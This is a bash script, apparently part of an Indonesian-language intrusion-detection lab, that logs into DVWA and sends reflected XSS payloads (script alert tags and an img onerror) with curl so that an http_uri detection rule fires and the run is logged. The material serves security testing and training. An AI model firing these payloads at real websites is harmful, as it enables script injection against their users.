#!/usr/bin/env bash
# xss.sh — Skenario S3: XSS reflected.
# attack_type: web_xss | expected_severity: medium | alat: curl
# Jalankan di kontainer attacker:
#   docker compose -f lab/docker-compose.yml exec \
#     -e LAB_ACK=I_AM_IN_THE_LAB attacker /lab/scripts/xss.sh

set -euo pipefail
# shellcheck source=/dev/null
source "$(dirname "$0")/_common.sh"
# shellcheck source=/dev/null
source "$(dirname "$0")/_dvwa.sh"

dvwa_login

PAYLOAD="<script>alert('XSS')</script>"
echo "[S3] XSS reflected ke http://$TARGET/vulnerabilities/xss_r/"
curl -s -b "$DVWA_COOKIE" -G "http://$TARGET/vulnerabilities/xss_r/" \
  --data-urlencode "name=$PAYLOAD" >/dev/null 2>&1 || true

# Beberapa variasi payload agar rule http_uri terpicu.
for variant in "<script>alert(1)</script>" "<img src=x onerror=alert(1)>"; do
  curl -s -b "$DVWA_COOKIE" -G "http://$TARGET/vulnerabilities/xss_r/" \
    --data-urlencode "name=$variant" >/dev/null 2>&1 || true
done

log_run "xss-$(date +%s)" "web_xss" "medium" "curl" \
  "XSS reflected pada parameter name DVWA"
